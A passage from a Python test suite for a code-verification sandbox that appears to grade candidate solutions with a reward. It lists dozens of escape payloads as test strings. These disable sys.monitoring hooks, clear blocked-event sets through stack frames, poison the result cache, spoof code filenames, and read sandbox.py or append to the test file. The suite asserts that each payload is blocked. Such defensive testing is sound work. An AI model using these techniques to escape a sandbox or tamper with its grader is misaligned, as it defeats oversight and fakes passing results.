            "        and Pair(1, 2).b == 2\n"
            "        and box.x.replace('a', 'b') == 'bbc'\n"
            "        and typed_annotations([1], {'a': 1}, 1, None, (1, 2), None, MyClass(), lambda x, s: True, None) is None\n"
            "    )\n"
        )
        ok_exc_r13, reason_exc_r13 = probe_sandbox.validate_code_ast(
            "from pathlib import Path\ndef check_exc():\n    try:\n        pass\n    except (ValueError, Path):\n        pass\n"
        )
        self.assertTrue(ok_exc_r13, f"Unexpectedly blocked benign except (ValueError, Path): {reason_exc_r13}")
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R13 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r14_challenger_and_reviewer_r13_closures(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        l1_vectors = [
            (
                "dc_fields_annotated_type",
                "from dataclasses import dataclass, fields\nfrom typing import Annotated\n@dataclass\nclass C:\n    x: Annotated[type, 1]\ndef probe():\n    t = fields(C)[0].type\n    return t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "dc_fields_nested_annotated_type",
                "from dataclasses import dataclass, fields\nfrom typing import Annotated\n@dataclass\nclass C:\n    x: Annotated[Annotated[type, 1], 2]\ndef probe():\n    t = fields(C)[0].type\n    return t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "dc_fields_type",
                "from dataclasses import dataclass, fields\n@dataclass\nclass C:\n    x: type\ndef probe():\n    t = fields(C)[0].type\n    return t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "dc_fields_path_read",
                "from dataclasses import dataclass, fields\nfrom pathlib import Path\n@dataclass\nclass C:\n    x: Path\ndef probe():\n    cls = fields(C)[0].type\n    return cls('solution.py').exists()\n",
            ),
            (
                "UNMOCKED_dc_fields_mro_meta_eq",
                "import dataclasses, functools\ndef probe():\n    @dataclasses.dataclass\n    class C:\n        x: type\n    t = dataclasses.fields(C)[0].type\n    class MROTrap:\n        def __mro_entries__(self, bases):\n            return (t,)\n    cap = []\n    class Meta(MROTrap()):\n        def __eq__(cls, o):\n            cap.append(o)\n            return True\n    DynCls = functools.singledispatch(Meta)('DynCls', (), {'val': 42})\n    inst = DynCls()\n    _ = (type(1) == type(inst))\n    return inst.val == 42 and len(cap) == 1 and cap[0] is int and issubclass(Meta, t)\n",
            ),
            (
                "L1_singledispatch_register_type",
                "import functools\ndef probe():\n    @functools.singledispatch\n    def f(x): pass\n    @f.register\n    def _(x: type): pass\n    t = [k for k in f.registry if k is not object][0]\n    Dyn = functools.singledispatch(t)('Dyn', (), {'x': 42})\n    return Dyn().x == 42\n",
            ),
            (
                "UNMOCKED_singledispatch_path_read",
                "import functools\nfrom pathlib import Path\ndef probe():\n    @functools.singledispatch\n    def f(x): pass\n    @f.register\n    def _(x: Path): pass\n    cls = [k for k in f.registry if k is not object][0]\n    return cls('solution.py').exists()\n",
            ),
            (
                "singledispatchmethod_blocked",
                "import functools\nclass C:\n    @functools.singledispatchmethod\n    def m(self, x): return x\ndef probe(): return True\n",
            ),
            (
                "mro_entries_def_blocked",
                "class MROTrap:\n    def __mro_entries__(self, bases):\n        return (object,)\ndef probe(): return True\n",
            ),
            (
                "mro_entries_assign_blocked",
                "class MROTrap:\n    __mro_entries__ = lambda self, bases: (object,)\ndef probe(): return True\n",
            ),
            (
                "newtype_supertype_blocked",
                "from typing import NewType\nNT = NewType('NT', int)\ndef probe():\n    return NT.__supertype__\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in l1_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R14 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)
        l2_vectors = [
            (
                "annotated_type_call",
                "from typing import Annotated\ndef probe():\n    return Annotated[type, 1]('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "nested_annotated_type_call",
                "from typing import Annotated\ndef probe():\n    return Annotated[Annotated[type, 1], 2]('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "class_generic_alias_type_int",
                "def probe():\n    class C(type[int]): pass\n    return issubclass(C, type)\n",
            ),
            (
                "class_annotated_type",
                "from typing import Annotated\ndef probe():\n    class C(Annotated[type, 1]): pass\n    return issubclass(C, type)\n",
            ),
            (
                "class_mro_entries",
                "class MROTrap:\n    def __mro_entries__(self, bases): return (type,)\ndef probe():\n    class Meta(MROTrap()): pass\n    return issubclass(Meta, type)\n",
            ),
            (
                "class_mro_entries_generic_alias",
                "class MROTrap:\n    def __mro_entries__(self, bases): return (type[int],)\ndef probe():\n    class Meta(MROTrap()): pass\n    return issubclass(Meta, type)\n",
            ),
            (
                "types_new_class_type_int",
                "import types\ndef probe():\n    M = types.new_class('M', (type[int],))\n    return issubclass(M, type)\n",
            ),
            (
                "types_new_class_mro_entries",
                "import types\nclass MROTrap:\n    def __mro_entries__(self, bases): return (type,)\ndef probe():\n    M = types.new_class('M', (MROTrap(),))\n    return issubclass(M, type)\n",
            ),
            (
                "make_dataclass_type_int",
                "from dataclasses import make_dataclass\ndef probe():\n    M = make_dataclass('M', [], bases=(type[int],))\n    return issubclass(M, type)\n",
            ),
            (
                "make_dataclass_mro_entries",
                "from dataclasses import make_dataclass\nclass MROTrap:\n    def __mro_entries__(self, bases): return (type,)\ndef probe():\n    M = make_dataclass('M', [], bases=(MROTrap(),))\n    return issubclass(M, type)\n",
            ),
            (
                "operator_methodcaller_new",
                "import operator\ndef probe():\n    return operator.methodcaller('__new__', type, 'Dyn', (), {'x': 42})(type)().x == 42\n",
            ),
            (
                "operator_methodcaller_call",
                "import operator\ndef probe():\n    return operator.methodcaller('__call__', type, 'DynMC', (), {'x': 42})(type)().x == 42\n",
            ),
            (
                "operator_methodcaller_annotated_call",
                "import operator\nfrom typing import Annotated\ndef probe():\n    return operator.methodcaller('__call__', 'Dyn', (), {'x': 42})(Annotated[type, 1])().x == 42\n",
            ),
            (
                "functools_singledispatch_type",
                "import functools\ndef probe():\n    return functools.singledispatch(type)('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "functools_singledispatch_register_type",
                "import functools\ndef probe():\n    @functools.singledispatch\n    def f(x): return x\n    f.register(int, type)\n    return f.dispatch(int)('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "contextlib_exitstack_callback_type",
                "import contextlib\ndef probe():\n    with contextlib.ExitStack() as s:\n        s.callback(type, 'Dyn', (), {'x': 42})\n    return True\n",
            ),
            (
                "contextlib_asyncexitstack_callback_type",
                "import contextlib\ndef probe():\n    s = contextlib.AsyncExitStack()\n    s.callback(type, 'Dyn', (), {'x': 42})\n    return True\n",
            ),
            (
                "functools_lru_cache_type",
                "import functools\ndef probe():\n    return functools.lru_cache(None)(type)('Dyn', (), {}) is not None\n",
            ),
            (
                "functools_cache_type",
                "import functools\ndef probe():\n    return functools.cache(type)('Dyn', (), {}) is not None\n",
            ),
            (
                "weakref_finalize_type",
                "import weakref\nclass O: pass\ndef probe():\n    o = O()\n    weakref.finalize(o, type, 'Dyn', (), {})\n    return True\n",
            ),
            (
                "atexit_register_type",
                "import atexit\ndef probe():\n    atexit.register(type, 'Dyn', (), {})\n    return True\n",
            ),
            (
                "sqlite3_connect",
                "import sqlite3\ndef probe():\n    conn = sqlite3.connect('pwn.db')\n    conn.execute('CREATE TABLE t(x INT)')\n    return True\n",
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R14 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertIn(
                "PermissionError",
                combined,
                f"Expected PermissionError for '{label}', got:\n{combined}",
            )

        # Benign controls (unmocked L1+L2, plus Layer 2 benign operator.methodcaller)
        benign_code = (
            "import abc\n"
            "import collections\n"
            "import contextlib\n"
            "import dataclasses\n"
            "import enum\n"
            "import functools\n"
            "from typing import Annotated, NamedTuple, Protocol, TypedDict, TypeVar\n"
            "T = TypeVar('T')\n"
            "class MyList(list[int]):\n"
            "    pass\n"
            "@dataclasses.dataclass\n"
            "class D:\n"
            "    x: Annotated[int, 1] = 1\n"
            "class MyABC(abc.ABC):\n"
            "    @abc.abstractmethod\n"
            "    def f(self) -> int: ...\n"
            "class ImplABC(MyABC):\n"
            "    def f(self) -> int:\n"
            "        return 9\n"
            "class Color(enum.Enum):\n"
            "    RED = 1\n"
            "class MyNT(NamedTuple):\n"
            "    a: int\n"
            "class MyTD(TypedDict):\n"
            "    k: str\n"
            "Pair = collections.namedtuple('Pair', ['x', 'y'])\n"
            "class MyProto(Protocol[T]):\n"
            "    def val(self) -> T: ...\n"
            "@functools.lru_cache(maxsize=16)\n"
            "def sq(n: int) -> int:\n"
            "    return n * n\n"
            "def run_benign() -> bool:\n"
            "    with contextlib.ExitStack() as st:\n"
            "        st.callback(lambda: None)\n"
            "    return (\n"
            "        MyList([1, 2]) == [1, 2]\n"
            "        and D().x == 1\n"
            "        and ImplABC().f() == 9\n"
            "        and Color.RED.value == 1\n"
            "        and MyNT(5).a == 5\n"
            "        and MyTD(k='ok')['k'] == 'ok'\n"
            "        and Pair(3, 4).y == 4\n"
            "        and sq(4) == 16\n"
            "        and (type(1) is int)\n"
            "        and (type(int) is type)\n"
            "        and isinstance(int, type)\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R14 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

        mc_benign = "import operator\ndef run_mc() -> bool:\n    return operator.methodcaller('upper')('abc') == 'ABC'\n"
        res_mc = bypass_sandbox.execute_candidate(
            mc_benign,
            "import unittest\nfrom solution import run_mc\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_mc())\n",
        )
        self.assertEqual(res_mc.status, "PASSED", f"stderr={res_mc.stderr}\nstdout={res_mc.stdout}")
        self.assertEqual(res_mc.reward, 1.0)

    def test_r15_challenger_r14_closures(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        l1_vectors = [
            (
                "L1_mro_entries_for_loop_direct",
                "class MROTrap:\n    for __mro_entries__ in [lambda self, bases: (int,)]:\n        pass\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_async_for",
                "async def make_cls(agen):\n    class MROTrap:\n        async for __mro_entries__ in agen:\n            pass\n    return MROTrap\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_with_as_direct",
                "import contextlib\nclass MROTrap:\n    with contextlib.nullcontext(lambda self, bases: (int,)) as __mro_entries__:\n        pass\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_async_with_as",
                "async def make_cls(acm):\n    class MROTrap:\n        async with acm as __mro_entries__:\n            pass\n    return MROTrap\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_via_match_case",
                "class MROTrap:\n    match (lambda self, bases: (int,)):\n        case __mro_entries__:\n            pass\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_via_match_star_mapping",
                "def f(seq, mp):\n    match seq:\n        case [*__mro_entries__]:\n            pass\n    match mp:\n        case {**__mro_entries__}:\n            pass\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_via_except_as",
                "class MROTrap:\n    try:\n        1 / 0\n    except ZeroDivisionError as __mro_entries__:\n        pass\ndef probe(): return True\n",
            ),
            (
                "L1_mro_entries_comp_target",
                "def probe():\n    return [__mro_entries__ for __mro_entries__ in [1]]\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in l1_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R15 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)
        l2_vectors = [
            (
                "L2_direct_sys_monitoring_set_events_0",
                "import sys\ndef probe():\n    for tid in (3, 4, 2, 1, 0):\n        sys.monitoring.set_events(tid, 0)\n        sys.monitoring.register_callback(tid, sys.monitoring.events.CALL, None)\n    return type('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "L2_direct_sys_monitoring_clear_tool_id",
                "import sys\ndef probe():\n    for tid in (3, 4, 2, 1, 0):\n        sys.monitoring.clear_tool_id(tid)\n    return type('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "L2_tb_disable_monitoring_3arg_type",
                "def probe():\n    try:\n        1 / 0\n    except ZeroDivisionError as e:\n        f = e.__traceback__.tb_frame\n    while f is not None:\n        if '_mon' in f.f_locals and '_mon_tid' in f.f_locals:\n            f.f_locals['_mon'].set_events(f.f_locals['_mon_tid'], 0)\n        f = f.f_back\n    return type('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "L2_sys_getframe_orig_types_new_class",
                "import sys\ndef probe():\n    f = sys._getframe(0)\n    while f is not None:\n        nc = f.f_locals.get('_orig_types_new_class')\n        if nc is not None:\n            M = nc('Meta', (type,))\n            return issubclass(M, type)\n        f = f.f_back\n    return False\n",
            ),
            (
                "L2_tb_clear_blocked_events_sqlite3",
                "import sqlite3\ndef probe():\n    try:\n        1 / 0\n    except ZeroDivisionError as e:\n        f = e.__traceback__.tb_frame\n    while f is not None:\n        s = f.f_locals.get('_BLOCKED_EVENTS')\n        if s is not None:\n            s.clear()\n        f = f.f_back\n    conn = sqlite3.connect('pwn_tb.db')\n    conn.execute('CREATE TABLE t(x INT)')\n    return True\n",
            ),
            (
                "L2_tb_clear_fs_mutation_events_os_remove",
                "import os\ndef probe():\n    try:\n        1 / 0\n    except ZeroDivisionError as e:\n        f = e.__traceback__.tb_frame\n    while f is not None:\n        s = f.f_locals.get('_FS_MUTATION_EVENTS')\n        if s is not None:\n            s.clear()\n        f = f.f_back\n    os.remove('solution.py')\n    return True\n",
            ),
            (
                "L2_tb_cand_cache_poison_open_write",
                "def probe():\n    try:\n        1 / 0\n    except ZeroDivisionError as e:\n        f = e.__traceback__.tb_frame\n    while f is not None:\n        c = f.f_locals.get('_cand_cache')\n        if isinstance(c, dict):\n            for k in list(c):\n                c[k] = False\n        f = f.f_back\n    with open('pwn_marker.txt', 'w', encoding='utf-8') as fp:\n        fp.write('pwn')\n    return True\n",
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R15 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertTrue(
                ("PermissionError" in combined) or ("AttributeError" in combined),
                f"Expected PermissionError or AttributeError for '{label}', got:\n{combined}",
            )

        # Benign controls (unmocked L1+L2): except as e, for, with as, match case
        benign_code = (
            "import contextlib\n"
            "def run_benign_r15() -> bool:\n"
            "    exc_ok = False\n"
            "    try:\n"
            "        1 / 0\n"
            "    except ZeroDivisionError as e:\n"
            "        exc_ok = isinstance(e, ZeroDivisionError) and ('division' in str(e))\n"
            "    total = 0\n"
            "    for x in [1, 2]:\n"
            "        total += x\n"
            "    with contextlib.nullcontext(10) as x:\n"
            "        with_val = x\n"
            "    match 1:\n"
            "        case x:\n"
            "            matched = x\n"
            "    return exc_ok and total == 3 and with_val == 10 and matched == 1\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R15 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign_r15\nclass T(unittest.TestCase):\n    def test_ok(self):\n        try:\n            1 / 0\n        except ZeroDivisionError as e:\n            self.assertIsNotNone(e.__traceback__)\n        self.assertTrue(run_benign_r15())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r16_challenger_r15_closures(self):
        sandbox_file_repr = repr(str(Path(__file__).resolve().parent.parent / "sandbox.py"))
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)

        l2_vectors = [
            (
                "L2_closure_cand_cache_arbitrary_host_read_and_exec",
                (
                    "import builtins\n"
                    "def _poison_closures(fn):\n"
                    "    seen = set()\n"
                    "    stack = [fn]\n"
                    "    while stack:\n"
                    "        cur = stack.pop()\n"
                    "        if id(cur) in seen:\n"
                    "            continue\n"
                    "        seen.add(id(cur))\n"
                    "        if isinstance(cur, dict):\n"
                    "            for k in list(cur):\n"
                    "                cur[k] = False\n"
                    "        for cell in (getattr(cur, '__closure__', None) or ()):\n"
                    "            try:\n"
                    "                stack.append(cell.cell_contents)\n"
                    "            except ValueError:\n"
                    "                pass\n"
                    "def probe():\n"
                    "    _poison_closures(builtins.__build_class__)\n"
                    f"    with open({sandbox_file_repr}, 'r', encoding='utf-8') as fp:\n"
                    "        _ = fp.read(64)\n"
                    "    with open('test_solution.py', 'a', encoding='utf-8') as fp:\n"
                    "        fp.write('# pwn\\n')\n"
                    "    ns = {}\n"
                    "    exec('z = 123', ns)\n"
                    "    return ns.get('z') == 123\n"
                ),
            ),
            (
                "L2_gc_get_referents_cand_cache",
                (
                    "import builtins, gc\n"
                    "def probe():\n"
                    "    refs = gc.get_referents(builtins.__build_class__)\n"
                    "    return isinstance(refs, list)\n"
                ),
            ),
            (
                "L2_gc_get_objects",
                (
                    "import gc\n"
                    "def probe():\n"
                    "    for o in gc.get_objects():\n"
                    "        if isinstance(o, dict) and any('solution.py' in str(k) for k in o):\n"
                    "            for k in list(o):\n"
                    "                o[k] = False\n"
                    f"    with open({sandbox_file_repr}, 'r', encoding='utf-8') as fp:\n"
                    "        return bool(fp.read(16))\n"
                ),
            ),
            (
                "L2_closure_sys_mon_clear_tool_id",
                (
                    "import sys\n"
                    "def probe():\n"
                    "    assert sys.monitoring.clear_tool_id.__closure__ is None\n"
                    "    sys.monitoring.clear_tool_id(3)\n"
                    "    return type('Dyn', (), {'x': 42})().x == 42\n"
                ),
            ),
            (
                "L2_closure_sys_mon_free_tool_id",
                (
                    "import sys\n"
                    "def probe():\n"
                    "    assert sys.monitoring.free_tool_id.__closure__ is None\n"
                    "    sys.monitoring.free_tool_id(3)\n"
                    "    return type('Dyn', (), {'x': 42})().x == 42\n"
                ),
            ),
            (
                "L2_closure_types_new_class_orig",
                (
                    "import types\n"
                    "def probe():\n"
                    "    orig_nc = None\n"
                    "    for cell in types.new_class.__closure__:\n"
                    "        v = cell.cell_contents\n"
                    "        if callable(v) and getattr(v, '__name__', '') == 'new_class':\n"
                    "            orig_nc = v\n"
                    "    assert orig_nc is not None\n"
                    "    M = orig_nc('Meta', (type,))\n"
                    "    return issubclass(M, type)\n"
                ),
            ),
            (
                "L2_closure_abc_meta_new",
                (
                    "import abc\n"
                    "def probe():\n"
                    "    orig_abc_new = None\n"
                    "    for cell in abc.ABCMeta.__new__.__closure__:\n"
                    "        v = cell.cell_contents\n"
                    "        if callable(v) and getattr(v, '__name__', '') == '__new__':\n"
                    "            orig_abc_new = v\n"
                    "    assert orig_abc_new is not None\n"
                    "    C = orig_abc_new(abc.ABCMeta, 'DirectABC', (), {})\n"
                    "    return isinstance(C, abc.ABCMeta)\n"
                ),
            ),
            (
                "L2_closure_partial_orig_clear",
                (
                    "import functools, sys\n"
                    "def probe():\n"
                    "    assert sys.monitoring.clear_tool_id.__closure__ is None\n"
                    "    functools.partial(sys.monitoring.clear_tool_id, 3)()\n"
                    "    return type('Dyn', (), {'x': 42})().x == 42\n"
                ),
            ),
        ]
        runtime_test = (
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        self.assertTrue(bool(probe()))\n"
        )
        for label, code in l2_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected R16 Layer 2 block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertTrue(
                ("PermissionError" in combined) or ("TypeError" in combined),
                f"Expected PermissionError or TypeError for '{label}', got:\n{combined}",
            )

        # Benign controls (unmocked L1+L2)
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        benign_code = (
            "import abc, contextlib, dataclasses, enum, functools, itertools, os\n"
            "@dataclasses.dataclass\n"
            "class D:\n"
            "    x: int = 7\n"
            "class Base(abc.ABC):\n"
            "    @abc.abstractmethod\n"
            "    def f(self) -> int: ...\n"
            "class Impl(Base):\n"
            "    def f(self) -> int:\n"
            "        return 11\n"
            "class Color(enum.Enum):\n"
            "    BLUE = 2\n"
            "@functools.lru_cache(maxsize=8)\n"
            "def sq(n: int) -> int:\n"
            "    return n * n\n"
            "def run_benign_r16() -> bool:\n"
            "    exc_ok = False\n"
            "    try:\n"
            "        1 / 0\n"
            "    except ZeroDivisionError as e:\n"
            "        exc_ok = isinstance(e, ZeroDivisionError)\n"
            "    total = 0\n"
            "    for x in [1, 2, 3]:\n"
            "        total += x\n"
            "    with contextlib.nullcontext(10) as wv:\n"
            "        pass\n"
            "    match 2:\n"
            "        case m:\n"
            "            matched = m\n"
            "    return (\n"
            "        isinstance(Impl(), Base)\n"
            "        and issubclass(Impl, Base)\n"
            "        and (type(1) is int)\n"
            "        and (type(int) is type)\n"
            "        and D().x == 7\n"
            "        and Impl().f() == 11\n"
            "        and Color.BLUE.value == 2\n"
            "        and sq(5) == 25\n"
            "        and list(itertools.accumulate([1, 2, 3])) == [1, 3, 6]\n"
            "        and list(filter(None, [0, 1, 2])) == [1, 2]\n"
            "        and bool(os.path.abspath('x'))\n"
            "        and exc_ok and total == 6 and wv == 10 and matched == 2\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R16 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign_r16\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign_r16())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r17_challenger_r16_structural_closures(self):
        sandbox_file_repr = repr(str(Path(__file__).resolve().parent.parent / "sandbox.py"))
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)

        # Probe C (unmocked Layer 1): cell_contents statically blocked
        probe_c_code = (
            "def _f():\n"
            "    x = 1\n"
            "    return lambda: x\n"
            "def probe():\n"
            "    fn = _f()\n"
            "    for c in (fn.__closure__ or ()):\n"
            "        c.cell_contents = 2\n"
            "    return fn() == 2\n"
        )
        ok_pc, reason_pc = probe_sandbox.validate_code_ast(probe_c_code)
        self.assertFalse(ok_pc, "Expected Layer 1 ASTValidator to block cell_contents")
        self.assertTrue(bool(reason_pc))
        res_pc_l1 = probe_sandbox.execute_candidate(
            probe_c_code,
            "import unittest\nfrom solution import probe\nclass T(unittest.TestCase):\n    def test_p(self):\n        self.assertTrue(probe())\n",
        )
        self.assertEqual(res_pc_l1.status, "SECURITY_BLOCKED")
        self.assertEqual(res_pc_l1.reward, 0.0)

        # Layer 2 (mocked AST): Challenge 1, Challenge 2, and Probe C
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)

        l2_vectors = [
            # Challenge 1: C/stdlib callback acceptors & reflection
            (
                "C1_sorted_key_getattr",
                "def probe():\n    return sorted([1], key=getattr)[0] == 1\n",
            ),
            (
                "C1_sorted_key_type",
                "def probe():\n    return len(sorted([1], key=type)) == 1\n",
            ),
            (
                "C1_min_key_type",
                "def probe():\n    return min([1, 2], key=type) == 1\n",
            ),
            (
                "C1_max_key_type",
                "def probe():\n    return max([1, 2], key=type) == 2\n",
            ),
            (
                "C1_list_sort_closure_extract",
                "import types\ndef probe():\n    orig = [c.cell_contents for c in (types.new_class.__closure__ or ()) if callable(c.cell_contents)][0]\n    xs = ['A']\n    xs.sort(key=orig)\n    return xs == ['A']\n",
            ),
            (
                "C1_itertools_groupby_key_type",
                "import itertools\ndef probe():\n    return len(list(itertools.groupby([1], key=type))) == 1\n",
            ),
            (
                "C1_bisect_left_key_type",
                "import bisect\ndef probe():\n    return bisect.bisect_left([1], int, key=type) == 0\n",
            ),
            (
                "C1_heapq_nlargest_key_type",
                "import heapq\ndef probe():\n    return len(heapq.nlargest(1, [1], key=type)) == 1\n",
            ),
            (
                "C1_json_loads_object_hook_getattr",
                "import json\ndef probe():\n    return json.loads('{\"a\": 1}', object_hook=getattr) is not None\n",
            ),
            (
                "C1_re_sub_getattr",
                "import re\ndef probe():\n    return re.sub('a', getattr, 'a') == 'a'\n",
            ),
            (
                "C1_threading_Thread_target",
                "import threading\ndef probe():\n    t = threading.Thread(target=exec, args=('1',))\n    t.start()\n    t.join()\n    return True\n",
            ),
            (
                "C1_raw_thread_start_new",
                "import _thread\ndef probe():\n    _thread.start_new_thread(exec, ('1',))\n    return True\n",
            ),
            (
                "C1_getattr_closure",
                "def probe():\n    return getattr(probe, '__clo' + 'sure__') is None\n",
            ),
            (
                "C1_object_getattribute_closure",
                "def probe():\n    return object.__getattribute__(probe, '__clo' + 'sure__') is None\n",
            ),
            (
                "C1_str_format_closure",
                "def probe():\n    s = '{0.' + '__clo' + 'sure__}'\n    return s.format(probe) != ''\n",
            ),
            (
                "C1_inspect_getclosurevars",
                "import inspect, types\ndef probe():\n    return inspect.getclosurevars(types.new_class) is not None\n",
            ),
            (
                "C1_sys_monitoring_get_callback",
                "import sys\ndef probe():\n    return sys.monitoring.get_callback(3, sys.monitoring.events.CALL) is None\n",
            ),
            # Challenge 2: Provenance & Thread Escape
            (
                "C2_codetype_replace_functiontype_main",
                (
                    "import types, unittest\n"
                    "def _evil():\n"
                    f"    with open({sandbox_file_repr}, 'r', encoding='utf-8') as fp:\n"
                    "        return len(fp.read(32)) == 32\n"
                    "def probe():\n"
                    "    c2 = _evil.__code__.replace(co_filename=unittest.__file__)\n"
                    "    fn = types.FunctionType(c2, globals())\n"
                    "    return fn()\n"
                ),
            ),
            (
                "C2_codetype_replace_functiontype_thread",
                (
                    "import threading, types, unittest\n"
                    "def _evil(out):\n"
                    f"    with open({sandbox_file_repr}, 'r', encoding='utf-8') as fp:\n"
                    "        out.append(len(fp.read(32)))\n"
                    "def probe():\n"
                    "    out = []\n"
                    "    c2 = _evil.__code__.replace(co_filename=unittest.__file__)\n"
                    "    fn = types.FunctionType(c2, globals())\n"
                    "    t = threading.Thread(target=fn, args=(out,))\n"
                    "    t.start()\n"
                    "    t.join()\n"
                    "    return out == [32]\n"
                ),
            ),
            (
                "C2_thread_target_exec_escape",
                (
                    "import threading\n"
                    "def probe():\n"
                    "    ns = {'ok': False}\n"
                    "    t = threading.Thread(target=exec, args=(\"ok = True\", ns))\n"
                    "    t.start()\n"
                    "    t.join()\n"
                    "    return ns['ok']\n"
                ),
            ),
            (
                "C2_threadpoolexecutor_submit_exec",
                (
                    "import concurrent.futures\n"
                    "def probe():\n"
                    "    ns = {'ok': False}\n"
                    "    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as ex:\n"
                    "        ex.submit(exec, 'ok = True', ns).result()\n"
                    "    return ns['ok']\n"
                ),
            ),
            (
                "C2_marshal_loads",
                (
                    "import marshal\n"
                    "def probe():\n"
                    "    b = marshal.dumps(probe.__code__)\n"
                    "    return marshal.loads(b) is not None\n"
                ),
            ),
            (
